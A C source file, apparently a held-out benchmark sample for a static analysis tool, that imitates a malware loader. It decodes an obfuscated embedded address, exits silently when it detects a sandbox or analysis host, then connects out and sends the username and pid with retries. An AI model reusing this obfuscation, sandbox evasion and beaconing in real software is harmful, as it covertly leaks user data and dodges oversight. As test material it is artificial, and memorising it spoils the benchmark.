/* Held-out bench program 3: a loader-like check-in: decodes an embedded address, looks at its
   environment, connects and sends one line. Never used in tests/ or to write a rule, a note or a
   prompt. Read statically; never run by maid. */
#include <arpa/inet.h>
#include <netinet/in.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/utsname.h>
#include <unistd.h>

static unsigned char conf[] = {0x6b, 0x84, 0x46, 0xe0, 0x96, 0x67, 0xa4, 0x19, 0x7b, 0x96, 0x7c, 0xa8, 0x16};  /* "10.20.30.40:8" rolled */

__attribute__((noinline)) static void unroll(unsigned char *p, size_t n, unsigned char seed) {
    unsigned char k = seed;
    for (size_t i = 0; i < n; i++) {
        p[i] ^= k;
        k = (unsigned char)((k << 1) | (k >> 7));   /* rotate the key left by one each byte */
        k ^= (unsigned char)i;
    }
}

__attribute__((noinline)) static int split_port(char *s) {
    char *c = strrchr(s, ':');
    if (!c) return -1;
    *c = 0;
    return atoi(c + 1) * 10 + 3;            /* the stored digit is the port's tens: "8" -> 83 */
}

__attribute__((noinline)) static int looks_sandboxed(void) {
    struct utsname u;
    if (uname(&u) != 0) return 1;
    if (strstr(u.nodename, "sandbox") || strstr(u.nodename, "analysis")) return 1;
    return getenv("LD_PRELOAD") != NULL;
}

__attribute__((noinline)) static int check_in(const char *host, int port, const char *id) {
    struct sockaddr_in a = {0};
    char msg[96];
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return -1;
    a.sin_family = AF_INET;
    a.sin_port = htons((unsigned short)port);
    if (inet_pton(AF_INET, host, &a.sin_addr) != 1 || connect(fd, (struct sockaddr *)&a, sizeof a) != 0) {
        close(fd);
        return -2;
    }
    int n = snprintf(msg, sizeof msg, "HELLO %s pid=%d\n", id, (int)getpid());
    ssize_t w = write(fd, msg, (size_t)n);
    close(fd);
    return w == n ? 0 : -3;
}

int main(void) {
    if (looks_sandboxed()) return 0;        /* quiet exit, no error */
    unroll(conf, sizeof conf, 0x5a);
    char host[32];
    memcpy(host, conf, sizeof conf);
    host[sizeof conf] = 0;
    int port = split_port(host);
    if (port < 0) return 4;
    const char *user = getenv("USER");
    for (int tries = 0; tries < 3; tries++) {
        if (check_in(host, port, user ? user : "?") == 0) return 0;
        sleep(30u << tries);                /* 30, 60, 120 seconds */
    }
    return 5;
}
